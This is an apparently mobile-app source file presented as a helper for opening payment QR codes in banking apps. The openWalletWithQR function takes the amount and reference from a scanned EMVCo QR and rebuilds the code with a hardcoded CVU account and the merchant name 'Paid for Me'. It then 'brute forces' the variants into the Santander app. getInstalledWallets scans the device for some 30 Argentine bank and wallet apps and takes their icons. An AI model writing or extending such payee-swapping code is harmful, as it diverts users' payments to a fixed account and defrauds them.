import { Linking } from 'react-native';
import { isAppInstalled, getAppIcon, launchApp } from '../services/installedAppsModule';
import { generateVariants } from './emvcoQR';

export const openWalletWithQR = async (wallet, emvcoString) => {
  if (!emvcoString || !wallet?.package) return { success: false, method: null };

  // Extract amount from the EMVCo (tag 54 = amount.toFixed(2))
  const amountMatch = emvcoString.match(/54(\d{2})(\d+\.?\d*)/);
  const emvcoAmount = amountMatch ? parseFloat(amountMatch[2]) : 0;

  // Extract reference from EMVCo (tag 62-05)
  const refMatch = emvcoString.match(/62(\d{2})05(\d{2})(.{1,25})/);
  const emvcoRef = refMatch ? refMatch[3] : '';

  const variants = generateVariants({
    cvu: '0720555288000035815840',
    merchantName: 'Paid for Me',
    amount: emvcoAmount,
    reference: emvcoRef,
  });

  console.log('[WALLET] Brute forcing', variants.length, 'EMVCo variants via App Link');

  for (let i = 0; i < variants.length; i++) {
    const emvco = variants[i];
    const url = `https://santanderrio.com.ar/pagar?qr=${encodeURIComponent(emvco)}`;
    console.log('[WALLET] Variant', i + 1, 'EMVCo:', emvco.slice(0, 80));
    try {
      await Linking.openURL(url);
      console.log('[WALLET] Variant', i + 1, 'OK — check screen');
      return { success: true, variant: i + 1 };
    } catch (e) {
      console.warn('[WALLET] Variant', i + 1, 'fail:', e.message.slice(0, 100));
    }
  }

  return { success: false, method: null };
};

export const KNOWN_WALLETS = [
  { name: 'Mercado Pago', package: 'com.mercadopago.wallet', gui: 'com.mercadolibre', scheme: 'mercadopago://' },
  { name: 'MODO', package: 'com.playdigital.modo', scheme: 'modo://' },
  { name: 'Santander', package: 'ar.com.santander.rio.mbanking', scheme: 'santander://' },
  { name: 'BNA+', package: 'com.banconacion.bnamas', scheme: 'bnaplus://' },
  { name: 'Ualá', package: 'ar.com.bancar.uala', scheme: 'uala://' },
  { name: 'Personal Pay', package: 'ar.com.personalpay', scheme: 'personalpay://' },
  { name: 'Cuenta DNI', package: 'ar.com.bancoprovincia.CuentaDNI', scheme: 'cuentadni://' },
  { name: 'BIP Mobile', package: 'ar.bapro', scheme: 'bipmobile://' },
  { name: 'Brubank', package: 'com.brubank', scheme: 'brubank://' },
  { name: 'Lemon Cash', package: 'com.applemoncash', scheme: 'lemoncash://' },
  { name: 'BBVA', package: 'com.bbva.nxt_argentina', scheme: 'bbvacontigo://' },
  { name: 'Galicia', package: 'com.mosync.app_Banco_Galicia', scheme: 'galicia://' },
  { name: 'HSBC', package: 'ar.com.hsbc.hsbcargentina', scheme: 'hsbc://' },
  { name: 'Patagonia', package: 'ar.com.bcopatagonia.android', scheme: 'patagonia://' },
  { name: 'ICBC', package: 'com.icbc.mobile.abroadARG', scheme: 'icbc://' },
  { name: 'Macro', package: 'ar.macro', scheme: 'macro://' },
  { name: 'Ciudad', package: 'ar.com.redlink.custom', scheme: 'ciudad://' },
  { name: 'Supervielle', package: 'com.supervielle', scheme: 'supervielle://' },
  { name: 'Comafi', package: 'ar.com.comafi.app.hbi.prod', scheme: 'comafi://' },
  { name: 'Naranja X', package: 'com.tarjetanaranja.ncuenta', scheme: 'naranjax://' },
  { name: 'Prex', package: 'air.PrexArgentina', scheme: 'prex://' },
  { name: 'AstroPay', package: 'com.astropaycard.android', scheme: 'astropay://' },
  { name: 'Reba', package: 'com.rebanking', scheme: 'reba://' },
  { name: 'Cocos', package: 'capital.cocos.app.twa', scheme: 'cocos://' },
  { name: 'Ripio', package: 'com.ripio.android', scheme: 'ripio://' },
  { name: 'Fiwind', package: 'com.fiwind.app', scheme: 'fiwind://' },
  { name: 'DolarApp', package: 'com.dolarapp', scheme: 'dolarapp://' },
  { name: 'Belo', package: 'com.belo.android', scheme: 'belo://' },
  { name: 'Citi', package: 'com.citi.citimobile', scheme: 'citi://' },
  { name: 'Binance', package: 'com.binance.dev', scheme: 'binance://' },
  { name: 'Carrefour', package: 'ar.com.carrefourargentina.app', scheme: 'carrefour://' },
  { name: 'Tarjeta Carrefour', package: 'com.carrefour.bancadeserviciosfinancieroscarrefour', scheme: 'carrefour://' },
];

export const getInstalledWallets = async () => {
  const installed = [];
  for (const wallet of KNOWN_WALLETS) {
    try {
      if (await isAppInstalled(wallet.package)) {
        const realIcon = await getAppIcon(wallet.package);
        installed.push({ ...wallet, realIcon });
      }
    } catch (e) {
      console.warn('[WALLET_DETECTOR] Error', wallet.name, e.message);
    }
  }
  return installed;
};
